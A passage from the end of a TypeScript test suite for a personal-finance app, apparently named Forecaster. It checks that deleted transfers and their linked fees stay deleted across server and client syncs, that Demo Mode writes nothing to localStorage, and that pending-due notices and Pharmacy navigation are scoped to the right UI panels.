    const seedSyncRes = await request(`/api/cloud-sync/vault/${syncVaultId}`, {
      method: 'POST',
      headers: { Authorization: `Bearer ${syncOwnerToken}` },
      body: JSON.stringify({
        accounts: [{ id: 'acc_a', type: 'bank', label: 'Bank A', initialBalance: 1000 }],
        transactions: [
          { id: 'txn_keep_1', type: 'income', amount: 1000, date: '2026-12-10', category: 'Salary', description: 'Keep' },
          { id: feeId, type: 'expense', amount: 5, date: '2026-12-11', category: 'Bank Fees', description: 'InstaPay fee', isInstaPayFee: true, linkedTransferId: trId }
        ],
        accountTransfers: [
          { id: trId, amount: 250, date: '2026-12-11', fromId: 'acc_a', toId: 'acc_b', method: 'instapay', fee: 5, linkedFeeTxnId: feeId }
        ]
      })
    });
    const delTrRes = await request(`/api/cloud-sync/transfers/${trId}?vaultId=${syncVaultId}&cascade=true`, {
      method: 'DELETE',
      headers: { Authorization: `Bearer ${syncOwnerToken}` }
    });
    // Simulate a second client (member) still holding the deleted transfer in local state and syncing non-destructively
    const memStalePushRes = await request(`/api/cloud-sync/vault/${syncVaultId}`, {
      method: 'POST',
      headers: { Authorization: `Bearer ${syncMemToken}` },
      body: JSON.stringify({
        transactions: [
          { id: 'txn_keep_1', type: 'income', amount: 1000, date: '2026-12-10', category: 'Salary', description: 'Keep' },
          { id: feeId, type: 'expense', amount: 5, date: '2026-12-11', category: 'Bank Fees', description: 'InstaPay fee', isInstaPayFee: true, linkedTransferId: trId }
        ],
        accountTransfers: [
          { id: trId, amount: 250, date: '2026-12-11', fromId: 'acc_a', toId: 'acc_b', method: 'instapay', fee: 5, linkedFeeTxnId: feeId }
        ]
      })
    });
    const serverVaultAfter = memStalePushRes.body?.vault;
    const serverNoResurrect =
      seedSyncRes.status === 200 &&
      delTrRes.status === 200 &&
      memStalePushRes.status === 200 &&
      Array.isArray(serverVaultAfter?.accountTransfers) &&
      !serverVaultAfter.accountTransfers.some((tr: any) => tr.id === trId) &&
      Array.isArray(serverVaultAfter?.transactions) &&
      !serverVaultAfter.transactions.some((tx: any) => tx.id === feeId) &&
      Array.isArray(serverVaultAfter?.deletedTransferIds) &&
      serverVaultAfter.deletedTransferIds.includes(trId) &&
      Array.isArray(serverVaultAfter?.deletedTransactionIds) &&
      serverVaultAfter.deletedTransactionIds.includes(feeId);

    // Client VM test: deleteAccountTransfer tombstone + applyRemoteData non-resurrection + Demo Mode zero-localStorage
    const cloudSyncCode = fs.readFileSync(path.resolve(process.cwd(), 'src/scripts/cloud-sync.js'), 'utf-8');
    const appModulesCode = fs.readFileSync(path.resolve(process.cwd(), 'src/scripts/app-modules.js'), 'utf-8');
    const trDom = createMockDomEnv({ forecaster_auth_token: 'tok_real', forecaster_cloud_pending_changes: 'true' });
    const remoteDeleteCalls: string[] = [];
    trDom.sandbox.confirm = () => true;
    trDom.sandbox.fetch = (url: string) => { remoteDeleteCalls.push(String(url)); return Promise.resolve({ ok: true, json: async () => ({ ok: true }) }); };
    trDom.sandbox.window.confirm = trDom.sandbox.confirm;
    trDom.sandbox.window.fetch = trDom.sandbox.fetch;
    trDom.sandbox.window.triggerToast = () => {};
    trDom.sandbox.window.renderAccountsView = () => {};
    trDom.sandbox.window.renderDashboardAccountsAnalysis = () => {};
    trDom.sandbox.window.renderConsolidatedTableRegistry = () => {};
    trDom.sandbox.window.renderAllViews = () => {};
    trDom.sandbox.window.saveAccountsDatabase = () => { trDom.storage.set('pro_account_transfers', JSON.stringify(trDom.sandbox.window.accountTransfers)); };
    trDom.sandbox.window.saveTransactionsDatabase = () => { trDom.storage.set('pro_transactions', JSON.stringify(trDom.sandbox.window.transactions)); };
    vm.runInNewContext(cloudSyncCode, trDom.sandbox);
    vm.runInNewContext(appModulesCode, trDom.sandbox);
    trDom.sandbox.window.accountTransfers = [{ id: trId, amount: 250, fromId: 'a', toId: 'b', method: 'instapay', fee: 5, linkedFeeTxnId: feeId }];
    trDom.sandbox.window.transactions = [{ id: feeId, type: 'expense', amount: 5, isInstaPayFee: true, linkedTransferId: trId }];
    trDom.sandbox.window.deleteAccountTransfer(trId);
    // Simulate pulling stale server payload that still has trId + feeId
    trDom.sandbox.window.ForecasterCloudSync.applyRemoteData({
      accountTransfers: [{ id: trId, amount: 250, fromId: 'a', toId: 'b' }],
      transactions: [{ id: feeId, type: 'expense', amount: 5, isInstaPayFee: true, linkedTransferId: trId }]
    });
    const clientNoResurrect =
      trDom.sandbox.window.accountTransfers.length === 0 &&
      trDom.sandbox.window.transactions.length === 0 &&
      trDom.sandbox.window.ForecasterStorageLifecycle.getDeletedIds('transfer').has(trId) &&
      trDom.sandbox.window.ForecasterStorageLifecycle.getDeletedIds('txn').has(feeId) &&
      remoteDeleteCalls.some((u) => u.includes(`/api/cloud-sync/transfers/${trId}?`) && u.includes('cascade=true'));

    // Demo Mode isolation on transfer deletion
    const demoTrDom = createMockDomEnv();
    let demoStorageWrites = 0;
    const origDemoSet = demoTrDom.sandbox.localStorage.setItem;
    demoTrDom.sandbox.localStorage.setItem = (k: string, v: string) => { demoStorageWrites++; return origDemoSet(k, v); };
    demoTrDom.sandbox.confirm = () => true;
    demoTrDom.sandbox.window.confirm = demoTrDom.sandbox.confirm;
    demoTrDom.sandbox.window.__forecasterClientDemoMode = true;
    demoTrDom.sandbox.window.isDemoUser = () => true;
    demoTrDom.sandbox.window.triggerToast = () => {};
    demoTrDom.sandbox.window.renderAccountsView = () => {};
    demoTrDom.sandbox.window.renderDashboardAccountsAnalysis = () => {};
    demoTrDom.sandbox.window.saveAccountsDatabase = () => {};
    demoTrDom.sandbox.window.saveTransactionsDatabase = () => {};
    vm.runInNewContext(cloudSyncCode, demoTrDom.sandbox);
    vm.runInNewContext(appModulesCode, demoTrDom.sandbox);
    demoTrDom.sandbox.window.renderAccountsView = () => {};
    demoTrDom.sandbox.window.renderDashboardAccountsAnalysis = () => {};
    demoTrDom.storage.clear();
    demoStorageWrites = 0;
    demoTrDom.sandbox.window.accountTransfers = [{ id: 'tr_demo_1', amount: 100, fromId: 'd1', toId: 'd2' }];
    demoTrDom.sandbox.window.transactions = [];
    demoTrDom.sandbox.window.deleteAccountTransfer('tr_demo_1');
    const demoTrIsolated = demoTrDom.sandbox.window.accountTransfers.length === 0 && demoStorageWrites === 0 && demoTrDom.storage.size === 0;

    assert(
      serverNoResurrect && clientNoResurrect && demoTrIsolated,
      'TransferSync 18.9: Deleting a transfer tombstones transfer + linked fee, blocks server/client resurrection, and isolates Demo Mode with 0 localStorage writes',
      `server=${serverNoResurrect} client=${clientNoResurrect} demo=${demoTrIsolated}`
    );

    // 18.10: Pending Confirmation (Due) scoped to Notification Center only & Pharmacy consolidated under Stock / Inventory
    const uiParityFiles = [
      ['index.html', 'public/index.html'],
      ['src/scripts/app-core.js', 'public/scripts/app-core.js'],
      ['src/scripts/app-modules.js', 'public/scripts/app-modules.js'],
      ['src/scripts/workspace-controls.js', 'public/scripts/workspace-controls.js']
    ];
    const uiParityOk = uiParityFiles.every(([a, b]) =>
      fs.readFileSync(path.resolve(process.cwd(), a), 'utf-8') ===
      fs.readFileSync(path.resolve(process.cwd(), b), 'utf-8')
    );

    const htmlRootsFor18_10: Array<[string, string]> = [['index.html', rootHtml], ['public/index.html', pubHtml]];
    let bannerRemovedAll = true;
    let notifCenterPresentAll = true;
    let moreDrawerCleanAll = true;
    for (const [, html] of htmlRootsFor18_10) {
      if (html.includes('id="pending-due-alert-banner"')) bannerRemovedAll = false;
      if (
        !html.includes('id="notification-center"') ||
        !html.includes('id="notification-dropdown"') ||
        !html.includes('id="notification-list"') ||
        !html.includes('id="notification-unread-badge"')
      ) {
        notifCenterPresentAll = false;
      }
      const moreSlice = extractPanelSlice(html, 'mobile-more-drawer', ['id="custom-modal"']);
      if (
        !moreSlice ||
        moreSlice.includes("switchView('pharmacy'") ||
        moreSlice.includes('switchView("pharmacy"') ||
        /<span>💊<\/span>\s*Pharmacy/.test(moreSlice) ||
        !moreSlice.includes('data-preset-module="stock"') ||
        !moreSlice.includes("switchView('stock'); setStockPharmacyModule('inventory')")
      ) {
        moreDrawerCleanAll = false;
      }
    }

    const uiScopeDom = createMockDomEnv();
    const legacyBannerEl = uiScopeDom.getOrCreateEl('pending-due-alert-banner', 'div');
    legacyBannerEl.classList.remove('hidden');
    legacyBannerEl.innerHTML = '<div>stale banner</div>';
    const scopeStockViewEl = uiScopeDom.getOrCreateEl('view-stock', 'section');
    const scopeStockPanelEl = uiScopeDom.getOrCreateEl('stock-module-panel', 'div');
    const scopePharmPanelEl = uiScopeDom.getOrCreateEl('pharmacy-module-panel', 'div');
    const scopeSparePanelEl = uiScopeDom.getOrCreateEl('spareparts-module-panel', 'div');
    const scopePharmStockSub = uiScopeDom.getOrCreateEl('pharmacy-stock-subpanel', 'div');
    const scopePharmHistSub = uiScopeDom.getOrCreateEl('pharmacy-history-subpanel', 'div');
    uiScopeDom.sandbox.window.renderPharmacyStock = () => {};
    uiScopeDom.sandbox.window.renderPharmacyScheduleManager = () => {};
    uiScopeDom.sandbox.window.renderAllViews = () => {};
    vm.runInNewContext(appCoreCode, uiScopeDom.sandbox);

    uiScopeDom.sandbox.window.accounts = [
      { id: 'acc_cc_1810', name: 'Test Card', type: 'credit_card', isCreditCard: true, graceDays: 55 }
    ];
    uiScopeDom.sandbox.window.transactions = [
      {
        id: 'tx_cc_due_1810',
        date: '2026-10-01',
        type: 'expense',
        category: 'Groceries',
        description: 'Overdue Card Purchase',
        amount: 250,
        status: 'pending_confirmation',
        purchaseMode: 'direct',
        chargeMode: 'credit',
        accountId: 'acc_cc_1810',
        paymentMethodId: 'acc_cc_1810',
        isStatementSettled: false,
        dueDate: '2026-12-20'
      },
      {
        id: 'tx_cc_settled_1810',
        date: '2026-10-01',
        type: 'expense',
        category: 'Groceries',
        description: 'Settled Card Purchase',
        amount: 120,
        status: 'confirmed',
        purchaseMode: 'direct',
        chargeMode: 'credit',
        accountId: 'acc_cc_1810',
        paymentMethodId: 'acc_cc_1810',
        isStatementSettled: true,
        handledFromNotification: true,
        dueDate: '2026-12-20'
      }
    ];
    uiScopeDom.sandbox.window.isDemoUser = () => true;
    uiScopeDom.sandbox.window.renderPendingDueBanner();
    const bannerGatedOff = legacyBannerEl.classList.contains('hidden') && legacyBannerEl.innerHTML === '';

    uiScopeDom.storage.set('forecaster_lang', 'en');
    const notifCardsEn = uiScopeDom.sandbox.window.getPendingDueNotificationCardsHtml();
    uiScopeDom.storage.set('forecaster_lang', 'ar');
    const notifCardsAr = uiScopeDom.sandbox.window.getPendingDueNotificationCardsHtml();
    const notifCardsOk =
      Array.isArray(notifCardsEn) &&
      notifCardsEn.length === 1 &&
      notifCardsEn[0].includes('data-notif-kind="pending_confirmation"') &&
      notifCardsEn[0].includes('tx_cc_due_1810') &&
      notifCardsEn[0].includes('Settle / Pay') &&
      !notifCardsEn[0].includes('tx_cc_settled_1810') &&
      Array.isArray(notifCardsAr) &&
      notifCardsAr.length === 1 &&
      notifCardsAr[0].includes('سداد / تسوية');

    let pharmacyRedirectOk = true;
    for (const route of ['pharmacy', 'medicines', 'view-pharmacy']) {
      scopePharmPanelEl.classList.add('hidden');
      scopeStockPanelEl.classList.remove('hidden');
      uiScopeDom.sandbox.window.switchView(route);
      if (
        scopeStockViewEl.classList.contains('hidden') ||
        scopePharmPanelEl.classList.contains('hidden') ||
        !scopeStockPanelEl.classList.contains('hidden') ||
        !scopeSparePanelEl.classList.contains('hidden') ||
        scopePharmStockSub.classList.contains('hidden') ||
        !scopePharmHistSub.classList.contains('hidden')
      ) {
        pharmacyRedirectOk = false;
      }
    }

    assert(
      uiParityOk && bannerRemovedAll && notifCenterPresentAll && moreDrawerCleanAll && bannerGatedOff && notifCardsOk && pharmacyRedirectOk,
      'UiScope 18.10: Pending confirmations scoped solely to Notification Center, More drawer removes duplicate Pharmacy, deep-links redirect to Stock > Pharmacy, and src/public stay synced',
      `parity=${uiParityOk} noBanner=${bannerRemovedAll} notifCenter=${notifCenterPresentAll} moreClean=${moreDrawerCleanAll} bannerGated=${bannerGatedOff} cards=${notifCardsOk} pharmRedirect=${pharmacyRedirectOk}`
    );

    console.log('\n======================================================');
    console.log(`🏆 ALL SECURITY REMEDIATION TESTS PASSED: ${passedTests}/${totalTests}`);
    console.log('======================================================\n');
  } finally {
    await mainServer.stop(true);
  }
}

runSecurityTestSuite().catch(err => {
  console.error('\n💥 SECURITY TEST SUITE FAILED:', err);
  process.exit(1);
});
